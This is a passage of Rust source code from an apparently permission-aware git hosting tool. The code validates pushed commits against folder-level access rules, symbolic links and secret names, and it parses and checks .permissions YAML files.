    let mut base_dirs: BTreeSet<&str> = BTreeSet::new();
    for f in &base_files {
        let mut d = parent_dir(f);
        while !d.is_empty() {
            base_dirs.insert(d);
            d = parent_dir(d);
        }
    }
    let mut folded_at_base: BTreeMap<String, BTreeSet<&str>> = BTreeMap::new();
    for p in base_files.iter().chain(base_dirs.iter()) {
        folded_at_base.entry(fold(p)).or_default().insert(p);
    }
    let differs_from_upstream = |p: &str| {
        folded_at_base
            .get(&fold(p))
            .is_some_and(|s| s.iter().any(|u| *u != p))
    };

    // Pushed paths present after their commit: mutually ambiguous names.
    let mut pushed_prefixes: BTreeMap<String, BTreeSet<&str>> = BTreeMap::new();
    for c in commits.iter().flat_map(|c| &c.changes) {
        if c.new.is_some() {
            for q in prefixes(&c.path) {
                pushed_prefixes.entry(fold(q)).or_default().insert(q);
            }
        }
    }

    // Sequential per-commit validation starting from base commit H.
    const UNSUPPORTED: &str = "unsupported folder name";
    let mut current_acl = base_acl.clone();
    let mut current_files = base_files.clone();
    let mut current_rights: BTreeMap<String, RightsText> = ctx
        .base_rights
        .iter()
        .map(|(p, t)| (p.clone(), RightsText::Text(t.clone())))
        .collect();
    let mut hidden_current: Option<BTreeSet<&str>> = None;
    let mut rights_acl_valid = true;
    let mut commit_states: Vec<(bool, Option<Acl>)> = Vec::with_capacity(commits.len());
    let mut link_state = links.map(|links| {
        LinkState::new(
            links,
            workflow_authority,
            &base_files,
            base_acl,
            user,
            hidden_links,
        )
    });

    for commit in commits {
        let atomic_admin = is_atomic_repository_admin_commit(&current_acl, user, commit);
        let touches_hidden_now = |p: &str| {
            touches_hidden(&hidden_at_base, p)
                || hidden_current
                    .as_ref()
                    .is_some_and(|hidden| touches_hidden(hidden, p))
        };

        let commit_deleted: BTreeSet<&str> = commit
            .changes
            .iter()
            .filter(|ch| ch.new.is_none())
            .map(|ch| ch.path.as_str())
            .collect();
        let workflow_collision = |p: &str| {
            let prefix = format!("{p}/");
            prefixes(p).any(|q| q != p && current_files.contains(q) && !commit_deleted.contains(q))
                || current_files
                    .iter()
                    .any(|q| q.starts_with(&prefix) && !commit_deleted.contains(q))
        };

        // Links are judged with the rules this commit leaves behind. Unless they can be allowed,
        // the refusal does not wait for them.
        let links_possible = link_state.as_ref().is_some_and(|state| {
            state.allowed(&current_acl) || commit.changes.iter().any(|c| c.path == ".permissions")
        });

        // 1. Per-path checks against the effective ACL and file tree produced by the previous commit.
        let mut commit_unauthorized = false;
        let mut unauthorized_paths: BTreeSet<&str> = BTreeSet::new();
        for c in &commit.changes {
            let p = c.path.as_str();
            let name = base_name(p);
            let variant = is_permissions_variant(name);
            // Write permission, evaluated against `current_acl` and `current_files` before this commit.
            let workflow_dir_for_auth = workflow_authority
                .then(|| {
                    workflow_dir_or_root(p)
                        .map(str::to_string)
                        .or_else(|| workflow_variant_dir(p))
                })
                .flatten();
            let allowed = if is_github_workflow_path(p) {
                current_acl.is_admin(user)
            } else if let Some(dir) = workflow_dir_for_auth.as_deref() {
                current_acl.dir_role(user, dir) == Some(Role::Admin)
            } else if p.starts_with(".org/") {
                current_acl.is_admin(user)
            } else if name == ".permissions" || variant {
                current_acl.dir_role(user, parent_dir(p)) == Some(Role::Admin)
            } else {
                let creating = !current_files.contains(p);
                current_acl.file_role(user, p) >= Some(Role::Write)
                    && (!creating || current_acl.dir_role(user, parent_dir(p)) >= Some(Role::Write))
            };
            let wf_variant = workflow_authority && is_workflow_variant(p);
            let collides = touches_hidden_now(p)
                || link_state
                    .as_ref()
                    .is_some_and(|state| state.covers_masked(c, &commit_deleted))
                || (c.new.is_some() && is_github_workflow_path(p) && workflow_collision(p))
                || prefixes(p)
                    .filter(|q| {
                        !(variant && *q == p) && !(wf_variant && (*q == p || *q == parent_dir(p)))
                    })
                    .any(&differs_from_upstream);
            let mut workflow_secret_unauthorized = false;
            if workflow_authority && allowed && workflow_dir_or_root(p).is_some() {
                let old_text =
                    c.old
                        .as_ref()
                        .and_then(|e| e.text.as_deref())
                        .or_else(|| match current_rights.get(p) {
                            Some(RightsText::Text(s)) => Some(s.as_str()),
                            _ => None,
                        });
                let secret_dirs = workflow_changed_secret_dirs(
                    old_text,
                    c.new.as_ref().and_then(|e| e.text.as_deref()),
                );
                workflow_secret_unauthorized = secret_dirs.into_iter().any(|dir| {
                    let authorized_secret_folder =
                        current_acl.perms.get(&dir).is_some_and(|perm| {
                            !perm.folder.inherit && !perm.folder.secrets_ci.is_empty()
                        }) && current_acl.dir_role(user, &dir) == Some(Role::Admin);
                    !authorized_secret_folder
                });
            }
            if !allowed || collides || workflow_secret_unauthorized {
                commit_unauthorized = true;
                unauthorized_paths.insert(p);
                reasons.add(Some(&commit.id), Refusal::new(p, Code::Unauthorized));
                continue;
            }
            if variant {
                reasons.add(
                    Some(&commit.id),
                    Refusal::with(
                        p,
                        Code::Format,
                        "reserved name, only lowercase .permissions is accepted",
                    ),
                );
            }
            if workflow_authority && is_workflow_variant(p) {
                reasons.add(
                    Some(&commit.id),
                    Refusal::with(
                        p,
                        Code::Format,
                        "reserved name, only lowercase .gitfacet/ci.yaml is accepted",
                    ),
                );
            }
            if let Some(new) = &c.new {
                if p.chars().any(char::is_control) {
                    // Path is echoed in the refusal line: never return newlines or control chars.
                    let shown: String = p
                        .chars()
                        .map(|ch| if ch.is_control() { '?' } else { ch })
                        .collect();
                    reasons.add(
                        Some(&commit.id),
                        Refusal::with(&shown, Code::Format, "control character in path"),
                    );
                }
                let special = match new.mode {
                    MODE_SYMLINK => !links_possible || is_policy_path(p),
                    mode => mode == MODE_GITLINK,
                };
                if special || name == ".gitmodules" {
                    reasons.add(
                        Some(&commit.id),
                        Refusal::with(p, Code::Format, NO_SPECIAL_FILES),
                    );
                }
                if p.starts_with(".org/") && rights_kind(p).is_none() {
                    reasons.add(
                        Some(&commit.id),
                        Refusal::with(p, Code::Format, "file not allowed in .org/"),
                    );
                }
                if prefixes(p).any(|q| pushed_prefixes.get(&fold(q)).is_some_and(|s| s.len() > 1)) {
                    reasons.add(
                        Some(&commit.id),
                        Refusal::with(
                            p,
                            Code::Format,
                            "ambiguous name: two pushed paths differ only by case or Unicode normalization",
                        ),
                    );
                }
                if new.size > ctx.max_file_bytes {
                    reasons.add(Some(&commit.id), Refusal::new(p, Code::FileTooLarge));
                }
                // 1b. Names that cannot be represented in a josh filter (SEC-14): a `.permissions`
                // in a folder outside the allowlist would make some identities' filters uncompilable.
                if name == ".permissions" && filter_path_ok(parent_dir(p)).is_err() {
                    reasons.add(
                        Some(&commit.id),
                        Refusal::with(p, Code::Format, UNSUPPORTED),
                    );
                }
            }
        }

        // 2. Permission files, validated in the state produced by this commit. Unauthorized
        // permission edits are never applied to the candidate state, so they cannot leak cross-file
        // errors or grant rights to subsequent commits (M11).
        let mut next_rights = current_rights.clone();
        let mut changed: Vec<&Change> = Vec::new();
        for c in &commit.changes {
            if (!needs_text(&c.path)
                || (!workflow_authority
                    && (is_workflow_path(&c.path) || is_workflow_variant(&c.path))))
                || unauthorized_paths.contains(c.path.as_str())
            {
                continue;
            }
            match &c.new {
                Some(e) => {
                    let t = match (&e.text, e.size > MAX_RIGHTS_FILE_BYTES) {
                        (_, true) => RightsText::TooBig(e.size),
                        (Some(t), false) => RightsText::Text(t.clone()),
                        (None, false) => RightsText::NotUtf8,
                    };
                    next_rights.insert(c.path.clone(), t);
                }
                None => {
                    next_rights.remove(&c.path);
                }
            }
            changed.push(c);
        }
        let mut commit_refused = false;
        for c in &changed {
            if let Err(msg) = validate_change(
                base_acl,
                &current_acl,
                user,
                &c.path,
                c.new.is_some(),
                &next_rights,
            ) {
                commit_refused = true;
                reasons.add(Some(&commit.id), Refusal::with(&c.path, Code::Format, msg));
            }
        }

        // Who administers the repository can change with the root rules, a group or the
        // directory: such a commit must leave at least one repository admin.
        let touches_admins = commit
            .changes
            .iter()
            .filter(|c| !unauthorized_paths.contains(c.path.as_str()))
            .any(|c| c.path == ".permissions" || c.path.starts_with(".org/"));
        let touches_org = changed.iter().any(|c| c.path.starts_with(".org/"));

        let post_acl = if changed.is_empty() {
            if rights_acl_valid {
                Some(current_acl.clone())
            } else {
                None
            }
        } else {
            // Rules of this state (backwards-compatible read) for computing readers and advancing ACL.
            let texts: Vec<(&str, &str)> = next_rights
                .iter()
                .filter_map(|(p, t)| match t {
                    RightsText::Text(t) => Some((p.as_str(), t.as_str())),
                    _ => None,
                })
                .collect();
            let valid = next_rights
                .values()
                .all(|t| matches!(t, RightsText::Text(_)));
            if valid {
                match Acl::from_files(texts) {
                    Ok(new_acl) => {
                        if touches_admins && new_acl.admins.is_empty() {
                            reasons.add(
                                Some(&commit.id),
                                Refusal::with(".permissions", Code::Format, NO_ADMIN),
                            );
                        }
                        for c in &changed {
                            if c.new.is_some() {
                                if let Some(dir) =
                                    permissions_dir(&c.path).filter(|d| !d.is_empty())
                                {
                                    if new_acl.perms.get(dir).is_some_and(|p| {
                                        !p.folder.inherit
                                            && new_acl.scope_admins(&p.folder).is_empty()
                                    }) {
                                        reasons.add(
                                            Some(&commit.id),
                                            Refusal::with(&c.path, Code::Format, NO_LOCAL_ADMIN),
                                        );
                                    }
                                }
                            }
                        }
                        if touches_org {
                            for (dir, perm) in &new_acl.perms {
                                if dir.is_empty() || perm.folder.inherit {
                                    continue;
                                }
                                let had_admin = current_acl.perms.get(dir).is_some_and(|p| {
                                    !p.folder.inherit
                                        && !current_acl.scope_admins(&p.folder).is_empty()
                                });
                                if !had_admin || !new_acl.scope_admins(&perm.folder).is_empty() {
                                    continue;
                                }
                                let preferred = changed.iter().find(|c| {
                                    c.path.starts_with(".org/groups/")
                                        && group_name(&c.path).is_some_and(|name| {
                                            perm.folder.grants.iter().any(|(principal, role)| {
                                                *role == Role::Admin
                                                    && principal == &format!("@{name}")
                                            })
                                        })
                                });
                                let fallback = changed
                                    .iter()
                                    .find(|c| c.path.starts_with(".org/"))
                                    .map(|c| c.path.as_str());
                                let path = preferred
                                    .map(|c| c.path.as_str())
                                    .or(fallback)
                                    .unwrap_or_else(|| directory_in(&next_rights));
                                let message = if can_reveal_dir(base_acl, &current_acl, user, dir) {
                                    format!(
                                        "{dir}/.permissions (inherit: false) would be left without any admin"
                                    )
                                } else {
                                    "a folder with inherit: false would be left without any admin"
                                        .into()
                                };
                                reasons.add(
                                    Some(&commit.id),
                                    Refusal::with(path, Code::Format, message),
                                );
                            }
                        }
                        Some(new_acl)
                    }
                    Err(e) => {
                        // The directory links files together (every cited name must be declared):
                        // its errors are refusals, otherwise the pushed tip would make the repo unavailable.
                        for msg in e.0.iter() {
                            if msg.contains(IDENTITIES_PATH) || msg.contains(USERS_PATH) {
                                // Deleting the only directory: already refused by its own deletion.
                                if !next_rights.keys().any(|p| is_directory_path(p)) {
                                    commit_refused = true;
                                    continue;
                                }
                                commit_refused = true;
                                let text =
                                    sanitize_directory_error(base_acl, &current_acl, user, msg);
                                reasons.add(
                                    Some(&commit.id),
                                    Refusal::with(directory_in(&next_rights), Code::Format, text),
                                );
                            } else if let Some((dir, why)) = service_admin_error(msg) {
                                // Needs the directory to tell a service account: refused here.
                                // Never name a folder the caller cannot read at base H or acl_before.
                                let (p, text) = if can_reveal_dir(base_acl, &current_acl, user, dir)
                                {
                                    let path = if dir.is_empty() {
                                        ".permissions".to_string()
                                    } else {
                                        format!("{dir}/.permissions")
                                    };
                                    (path, msg.clone())
                                } else if let Some(group) = service_admin_group(why) {
                                    (format!(".org/groups/{group}.yaml"), why.to_string())
                                } else {
                                    (directory_in(&next_rights).to_string(), why.to_string())
                                };
                                commit_refused = true;
                                reasons
                                    .add(Some(&commit.id), Refusal::with(&p, Code::Format, text));
                            } else {
                                let first_changed = changed
                                    .first()
                                    .map(|c| c.path.as_str())
                                    .unwrap_or_else(|| directory_in(&next_rights));
                                let (candidate, why) = if let Some((dir, why)) =
                                    split_folder_error(msg)
                                {
                                    let perm_path = if dir.is_empty() {
                                        ".permissions".to_string()
                                    } else {
                                        format!("{dir}/.permissions")
                                    };
                                    (Some((dir, perm_path)), why.to_string())
                                } else if let Some((file, why)) = msg.split_once(": ") {
                                    (Some((parent_dir(file), file.to_string())), why.to_string())
                                } else {
                                    (None, msg.clone())
                                };
                                let (path, explanation) = match candidate {
                                    Some((dir, perm_path))
                                        if can_reveal_dir(base_acl, &current_acl, user, dir) =>
                                    {
                                        let matches_permission =
                                            changed.iter().any(|c| c.path == perm_path);
                                        let path = if matches_permission {
                                            perm_path
                                        } else {
                                            first_changed.to_string()
                                        };
                                        (path, if matches_permission { msg.clone() } else { why })
                                    }
                                    Some(_) | None => (first_changed.to_string(), why),
                                };
                                commit_refused = true;
                                reasons.add(
                                    Some(&commit.id),
                                    Refusal::with(path, Code::Format, explanation),
                                );
                            }
                        }
                        if !changed.is_empty() && !commit_refused {
                            reasons.add(
                                Some(&commit.id),
                                Refusal::with(
                                    changed
                                        .first()
                                        .map(|c| c.path.as_str())
                                        .unwrap_or_else(|| directory_in(&next_rights)),
                                    Code::Format,
                                    "invalid permission state",
                                ),
                            );
                        }
                        None
                    }
                }
            } else {
                None
            }
        };

        // 1b (continued): moving an exotic-named file across folders with different readers.
        if let Some(pairs) = exact_renames(&commit.changes) {
            let acl_for_rename = post_acl.as_ref().unwrap_or(&current_acl);
            let u = universe(acl_for_rename);
            for (src, dst) in pairs {
                let exotic = filter_path_ok(&src).is_err() || filter_path_ok(&dst).is_err();
                if exotic && readers(acl_for_rename, &u, &dst) != readers(acl_for_rename, &u, &src)
                {
                    reasons.add(
                        Some(&commit.id),
                        Refusal::with(dst.as_str(), Code::Format, UNSUPPORTED),
                    );
                }
            }
        }

        // 1c. Symbolic links, against the whole tree this commit produces.
        if let Some(state) = &mut link_state {
            let allowed = post_acl.as_ref().is_some_and(|acl| state.allowed(acl));
            for c in &commit.changes {
                let Some(new) = c.new.as_ref().filter(|e| e.mode == MODE_SYMLINK) else {
                    continue;
                };
                if unauthorized_paths.contains(c.path.as_str()) {
                    continue;
                }
                let why = if allowed {
                    pushed_target(&c.path, new)
                        .err()
                        .map(TargetError::explanation)
                } else {
                    Some(NO_SPECIAL_FILES)
                };
                if let Some(why) = why {
                    reasons.add(Some(&commit.id), Refusal::with(&c.path, Code::Format, why));
                }
            }
            // An ordinary edit of regular files changes neither a chain nor its readers, nor what
            // a linked folder may hold.
            let relevant = !changed.is_empty()
                || commit.changes.iter().any(|c| {
                    [&c.old, &c.new].into_iter().any(|e| {
                        e.as_ref()
                            .is_none_or(|e| matches!(e.mode, MODE_SYMLINK | MODE_GITLINK))
                    })
                });
            if relevant && !commit_unauthorized {
                let pushed: BTreeMap<&str, Option<&Entry>> = commit
                    .changes
                    .iter()
                    .map(|c| (c.path.as_str(), c.new.as_ref()))
                    .collect();
                for (path, entry) in &pushed {
                    state.tree.set(path, entry.map(pushed_node));
                }
                let usable = match &post_acl {
                    Some(acl) if allowed => state.tree.usable(acl),
                    _ => BTreeMap::new(),
                };
                if allowed {
                    let hidden = |p: &str| touches_hidden_now(p) || touches_hidden(hidden_links, p);
                    for (path, entry) in &pushed {
                        if entry.is_some_and(|e| e.mode == MODE_SYMLINK)
                            && usable
                                .get(*path)
                                .is_none_or(|chain| chain.hops().iter().any(|hop| hidden(hop)))
                        {
                            reasons.add(
                                Some(&commit.id),
                                Refusal::with(*path, Code::Format, UNUSABLE_TARGET),
                            );
                        }
                    }
                    // A link that worked before the commit and no longer does. Hidden from the
                    // caller, it is left alone: every facet masks it from this commit on.
                    for (link, chain) in &state.usable {
                        if usable.contains_key(link)
                            || pushed.contains_key(link.as_str())
                            || hidden(link)
                            || current_acl.file_role(user, link).is_none()
                        {
                            continue;
                        }
                        let culprit = breaking_path(chain, &pushed)
                            .or_else(|| changed.first().map(|c| c.path.as_str()))
                            .unwrap_or(commit.changes[0].path.as_str());
                        let shown: String = link
                            .chars()
                            .map(|ch| if ch.is_control() { '?' } else { ch })
                            .collect();
                        reasons.add(
                            Some(&commit.id),
                            Refusal::with(
                                culprit,
                                Code::Format,
                                format!("this change breaks the symbolic link \"{shown}\": update or remove that link first"),
                            ),
                        );
                    }
                }
                state.usable = usable;
            }
        }

        // Advance effective ACL and file tree ONLY if this commit had zero Unauthorized refusals.
        if !commit_unauthorized {
            let mut files_changed = false;
            for c in &commit.changes {
                if c.new.is_some() {
                    files_changed |= current_files.insert(c.path.as_str());
                } else {
                    files_changed |= current_files.remove(c.path.as_str());
                }
            }
            if !changed.is_empty() {
                current_rights = next_rights;
                rights_acl_valid = post_acl.is_some();
            }
            let mut acl_changed = false;
            if let Some(next_acl) = &post_acl {
                if !changed.is_empty() {
                    current_acl = next_acl.clone();
                    acl_changed = true;
                }
            }
            if acl_changed || files_changed {
                hidden_current = Some(hidden_paths_for(&current_acl, user, &current_files));
            }
        }

        commit_states.push((atomic_admin, post_acl));
    }

    // 3. Same readers per commit, only when there are no unauthorized refusals.
    if !reasons.has_unauthorized() {
        for (commit, (atomic_admin, state)) in commits.iter().zip(&commit_states) {
            let Some(state) = state else { continue };
            if commit.changes.is_empty() {
                continue;
            }
            if *atomic_admin {
                continue;
            }
            let u = universe(state);
            let rd = |p: &str| readers(state, &u, p);
            let first = rd(&commit.changes[0].path);
            if commit.changes.iter().all(|c| rd(&c.path) == first) {
                continue;
            }
            let renames_ok = exact_renames(&commit.changes).is_some_and(|pairs| {
                let dest0 = rd(&pairs[0].1);
                pairs
                    .iter()
                    .all(|(src, dst)| rd(dst) == dest0 && rd(dst).subset_of(&rd(src)))
            });
            if renames_ok {
                continue;
            }
            let p = commit
                .changes
                .iter()
                .map(|c| c.path.as_str())
                .min()
                .unwrap_or_default();
            if !reasons.0.contains_key(p) {
                reasons.add(Some(&commit.id), Refusal::new(p, Code::DifferentReaders));
            }
        }
    }

    // A commit context helps the caller locate a rejected change. It contains no additional
    // path information, so refusals for hidden paths remain opaque apart from the path the
    // caller attempted to push.
    for (refusal, commit_id) in reasons.0.values_mut() {
        if refusal.code == Code::EmptyCommit || refusal.path.starts_with("commit ") {
            continue;
        }
        if let Some(id) = commit_id.as_deref() {
            refusal.explanation = format!(
                "{}; commit {}; {PUSH_HELP_HINT}; {PARTIAL_CLONE_HINT}",
                refusal.explanation,
                short_commit(id),
            );
        }
    }

    reasons.0.into_values().map(|(r, _)| r).collect()
}

#[derive(Debug, Clone)]
enum RightsText {
    Text(String),
    TooBig(u64),
    NotUtf8,
}

/// Validates a created, modified, or deleted permission file in the `rights` state produced
/// by its commit. Error redaction hides any folder unreadable under either `base_acl` or `acl_before`.
fn validate_change(
    base_acl: &Acl,
    acl_before: &Acl,
    user: &str,
    path: &str,
    present: bool,
    rights: &BTreeMap<String, RightsText>,
) -> Result<(), String> {
    let kind = rights_kind(path);
    if !present {
        if let Some(name) = group_name(path).filter(|name| *name != ALL_GROUP) {
            if rights
                .keys()
                .any(|p| group_name(p).is_some_and(|n| n == name))
            {
                return Ok(());
            }
            let needle = format!("@{name}");
            let mut hidden_use = false;
            for (p, t) in rights {
                let Some(dir) = permissions_dir(p) else {
                    continue;
                };
                if p.starts_with(".org/") {
                    continue;
                }
                if let RightsText::Text(t) = t {
                    if grants_mention(t, &needle) {
                        if can_reveal_dir(base_acl, acl_before, user, dir) {
                            return Err(format!("group \"{name}\" is still used by {p}"));
                        }
                        hidden_use = true;
                    }
                }
            }
            if hidden_use {
                return Err(format!(
                    "group \"{name}\" is still used by a permissions file"
                ));
            }
            return Ok(());
        }
        return match kind {
            // Renaming `.org/users.yaml` to `.org/identities.yaml` deletes the legacy file: fine as
            // long as a directory remains.
            Some(RightsKind::Directory) => {
                if rights.keys().any(|p| is_directory_path(p)) {
                    Ok(())
                } else {
                    Err(format!("{IDENTITIES_PATH} is required"))
                }
            }
            _ => Ok(()),
        };
    }
    let Some(kind) = kind else {
        // Unrecognized file under .org/: already refused during per-path validation.
        return Ok(());
    };
    if path.starts_with(".org/") && base_name(path) == ".permissions" {
        return Err("file not allowed in .org/".into());
    }
    let text = match rights.get(path) {
        Some(RightsText::Text(t)) => t,
        Some(RightsText::TooBig(n)) => {
            return Err(format!(
                "permission file is {n} bytes, limit {MAX_RIGHTS_FILE_BYTES} bytes"
            ))
        }
        Some(RightsText::NotUtf8) | None => {
            return Err("unreadable permission file: UTF-8 encoding expected".into())
        }
    };
    let groups: BTreeSet<String> = rights
        .keys()
        .filter_map(|p| group_name(p))
        .filter(|n| *n != ALL_GROUP)
        .map(str::to_string)
        .collect();
    let map = yaml_map(text)?;
    match kind {
        RightsKind::Permissions => validate_permissions(&map, &groups, path == ".permissions"),
        RightsKind::Group(name) => validate_group(&name, &map),
        // Names, subjects, emails and owners are checked with the whole state (declared names)
        // by `Acl::from_files`; here the shape and the repository admins.
        RightsKind::Directory => validate_directory(path, &map),
        RightsKind::Workflow => {
            let dir =
                workflow_dir_or_root(path).ok_or_else(|| "invalid workflow path".to_string())?;
            let acl = acl_before;
            parse_workflow(path, text, dir, acl)
                .map(|_| ())
                .map_err(|e| e.to_string())
        }
    }
}

/// True if a `.permissions` file mentions principal `needle` in `grants` (tolerant read).
fn grants_mention(text: &str, needle: &str) -> bool {
    let Ok(Value::Mapping(m)) = yaml_serde::from_str::<Value>(text) else {
        return false;
    };
    let mention = |g: Option<&Value>| match g {
        Some(Value::Mapping(g)) => g.keys().any(|k| k.as_str() == Some(needle)),
        _ => false,
    };
    if mention(m.get("grants")) {
        return true;
    }
    match m.get("files") {
        Some(Value::Mapping(files)) => files.values().any(|f| match f {
            Value::Mapping(f) => mention(f.get("grants")),
            _ => false,
        }),
        _ => false,
    }
}

type Map = Vec<(String, Value)>;

/// Single YAML document whose root is a string-keyed mapping, without anchors, aliases,
/// tags, or duplicate keys.
pub(crate) fn yaml_map(text: &str) -> Result<Map, String> {
    if has_anchor_or_alias(text) {
        return Err("YAML anchors, aliases, and tags are not allowed".into());
    }
    let v: Value = yaml_serde::from_str(text).map_err(|e| format!("invalid YAML: {e}"))?;
    let Value::Mapping(m) = v else {
        return Err("file must be a YAML mapping (keys and values)".into());
    };
    let mut out = Vec::with_capacity(m.len());
    for (k, v) in m {
        let Value::String(k) = k else {
            return Err("non-string key".into());
        };
        if matches!(v, Value::Tagged(_)) {
            return Err("YAML anchors, aliases, and tags are not allowed".into());
        }
        out.push((k, v));
    }
    Ok(out)
}

/// Coarse detector for YAML anchors (`&x`), aliases (`*x`), and tags (`!x`) in value position,
/// outside comments and quoted strings.
pub(crate) fn has_anchor_or_alias(text: &str) -> bool {
    for line in text.lines() {
        let mut in_single = false;
        let mut in_double = false;
        let mut prev = ' ';
        for c in line.chars() {
            match c {
                '\'' if !in_double => in_single = !in_single,
                '"' if !in_single => in_double = !in_double,
                '#' if !in_single && !in_double && (prev == ' ' || prev == '\t') => break,
                '&' | '*' | '!'
                    if !in_single && !in_double && matches!(prev, ' ' | '\t' | '[' | ',' | '{') =>
                {
                    return true
                }
                _ => {}
            }
            prev = c;
        }
    }
    false
}

/// Identifier: `^[a-z0-9][a-z0-9._-]*$`.
fn is_person_id(s: &str) -> bool {
    let mut chars = s.chars();
    matches!(chars.next(), Some(c) if c.is_ascii_lowercase() || c.is_ascii_digit())
        && chars
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '.' | '_' | '-'))
}

/// Group name: `^[a-z0-9][a-z0-9-]*$`.
fn is_group_name(s: &str) -> bool {
    let mut chars = s.chars();
    matches!(chars.next(), Some(c) if c.is_ascii_lowercase() || c.is_ascii_digit())
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

fn unsupported(key: &str) -> Option<&'static str> {
    match key {
        "files" => Some(
            "key \"files\" is not supported in the MVP; place the file in a subfolder with inherit: false",
        ),
        "push_mode" => {
            Some("key \"push_mode\" is not supported in the MVP (all pushes go directly to main)")
        }
        "history_on_grant" => Some(
            "key \"history_on_grant\" is not supported in the MVP (nothing prior to the grant is shown)",
        ),
        "owners" => Some(
            "key \"owners\" is not supported in the MVP (only repository admins modify .org/)",
        ),
        _ => None,
    }
}

fn check_keys(map: &Map, allowed: &[&str]) -> Result<(), String> {
    for (k, _) in map {
        if allowed.contains(&k.as_str()) {
            continue;
        }
        return Err(match unsupported(k) {
            Some(m) => m.to_string(),
            None => format!("unknown key \"{k}\""),
        });
    }
    Ok(())
}

fn get<'a>(map: &'a Map, key: &str) -> Option<&'a Value> {
    map.iter().find(|(k, _)| k == key).map(|(_, v)| v)
}

fn check_version(map: &Map, expected: u64) -> Result<(), String> {
    match get(map, "version") {
        Some(Value::Number(n)) if n.as_u64() == Some(expected) => Ok(()),
        _ => Err(format!("version must be {expected}")),
    }
}

/// `root`: the repository root's `.permissions`, which has nothing to inherit from.
pub(crate) fn validate_permissions(
    map: &Map,
    groups: &BTreeSet<String>,
    root: bool,
) -> Result<(), String> {
    check_keys(
        map,
        &["version", "inherit", "grants", "secrets", "symlinks"],
    )?;
    check_version(map, 2)?;
    parse_symlinks(root, 2, get(map, "symlinks"))?;
    match get(map, "inherit") {
        None | Some(Value::Bool(_)) => {}
        Some(_) => return Err("inherit must be true or false".into()),
    }
    // Repository admins don't see inside a folder that doesn't inherit: without an admin of its
    // own, nobody could ever change who has access there.
    let closed = matches!(get(map, "inherit"), Some(Value::Bool(false)));
    // Said out loud below the root: whether a folder opens to its parents' rules is never a default.
    let missing_inherit = !root && get(map, "inherit").is_none();
    let grants = match get(map, "grants") {
        None if closed => return Err(NO_LOCAL_ADMIN.into()),
        None if missing_inherit => return Err(NO_INHERIT.into()),
        None => return Ok(()),
        Some(Value::Mapping(g)) => g,
        Some(_) => return Err("grants must be a mapping (write grants: {} to grant none)".into()),
    };
    let mut seen = BTreeSet::new();
    for (k, v) in grants {
        let Some(k) = k.as_str() else {
            return Err("invalid principal (string expected)".into());
        };
        if !seen.insert(k) {
            return Err(format!("duplicate key \"{k}\""));
        }
        match k.strip_prefix('@') {
            Some(ALL_GROUP) => {}
            Some(g) => {
                if !groups.contains(g) {
                    return Err(format!("unknown group \"{g}\""));
                }
            }
            None => {
                if !is_person_id(k) {
                    return Err(format!("invalid principal \"{k}\" (lowercase only)"));
                }
            }
        }
        match v.as_str() {
            Some("read" | "write" | "admin") => {}
            Some(r) => return Err(format!("unknown role \"{r}\" (read, write, or admin)")),
            None => {
                return Err(format!(
                    "unknown role \"{}\" (read, write, or admin)",
                    yaml_scalar(v)
                ))
            }
        }
    }
    if let Some(secrets) = get(map, "secrets") {
        let Value::Mapping(secret_map) = secrets else {
            return Err("secrets must be a mapping".into());
        };
        let mut ci: Option<&Value> = None;
        for (k, v) in secret_map {
            let key = k
                .as_str()
                .ok_or_else(|| "secrets keys must be strings".to_string())?;
            match key { "ci" => ci = Some(v), "local" => return Err("secrets.local is not supported in V1: only write-only secrets.ci is supported; secrets.local is reserved for a future OIDC-vault-backed local feature".into()), _ => return Err(format!("unknown key \"{key}\" under secrets")) }
        }
        if let Some(Value::Sequence(names)) = ci {
            if names.len() > 100 {
                return Err("secrets.ci allows at most 100 entries".into());
            }
            let mut seen = BTreeSet::new();
            for name in names {
                let name = name
                    .as_str()
                    .ok_or_else(|| "secrets.ci entries must be strings".to_string())?;
                if !seen.insert(name) {
                    return Err(format!("duplicate secrets.ci name \"{name}\""));
                }
                if name.is_empty()
                    || name.len() > 64
                    || !name.as_bytes()[0].is_ascii_uppercase()
                    || !name
                        .bytes()
                        .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_')
                {
                    return Err(format!(
                        "invalid secrets.ci name \"{name}\" (expected ^[A-Z][A-Z0-9_]{{0,63}}$)"
                    ));
                }
                for prefix in ["GITHUB_", "GITFACET_"] {
                    if name.starts_with(prefix) {
                        return Err(format!(
                            "secrets.ci name \"{name}\" uses reserved prefix {prefix}"
                        ));
                    }
                }
            }
            if !names.is_empty() {
                if root {
                    return Err("non-empty secrets.ci is forbidden on the root .permissions".into());
                }
                if !closed {
                    return Err("non-empty secrets.ci requires explicit inherit: false".into());
                }
                if grants.contains_key("@all") {
                    return Err("non-empty secrets.ci cannot be used with grants @all".into());
                }
            }
        } else if ci.is_some() {
            return Err("secrets.ci must be a list of strings".into());
        }
    }
    if closed && !grants.values().any(|v| v.as_str() == Some("admin")) {
        return Err(NO_LOCAL_ADMIN.into());
    }
    if missing_inherit {
        return Err(NO_INHERIT.into());
    }
    Ok(())
}

fn yaml_scalar(v: &Value) -> String {
    yaml_serde::to_string(v)
        .map(|s| s.trim().to_string())
        .unwrap_or_default()
}

fn id_list(map: &Map, key: &str, required: bool) -> Result<Vec<String>, String> {
    match get(map, key) {
        None if required => Err(format!("{key} must contain at least one identifier")),
        None => Ok(vec![]),
        Some(Value::Sequence(s)) => {
            let mut out = Vec::with_capacity(s.len());
            for v in s {
                match v.as_str() {
                    Some(id) => out.push(id.to_string()),
                    None => return Err(format!("{key} must be a list of identifiers")),
                }
            }
            Ok(out)
        }
        Some(_) => Err(format!("{key} must be a list of identifiers")),
    }
}

/// A folder's `.permissions` must say whether it inherits.
pub(crate) const NO_INHERIT: &str = "inherit is required: write inherit: true or inherit: false";

/// A folder that doesn't inherit and names no admin of its own.
pub(crate) const NO_LOCAL_ADMIN: &str =
    "inherit: false needs at least one admin in this file: repository admins don't see inside";

/// A commit that would leave nobody to change `.org/` or the root rules.
pub(crate) const NO_ADMIN: &str =
    "the root .permissions must grant admin to at least one person (the repository admins)";

pub(crate) fn validate_directory(path: &str, map: &Map) -> Result<(), String> {
    let (key, version) = if path == IDENTITIES_PATH {
        ("identities", crate::parse::IDENTITIES_VERSION)
    } else {
        ("users", crate::parse::USERS_VERSION)
    };
    check_keys(map, &["version", key])?;
    check_version(map, u64::from(version))?;
    let entries = match get(map, key) {
        Some(Value::Mapping(u)) => u,
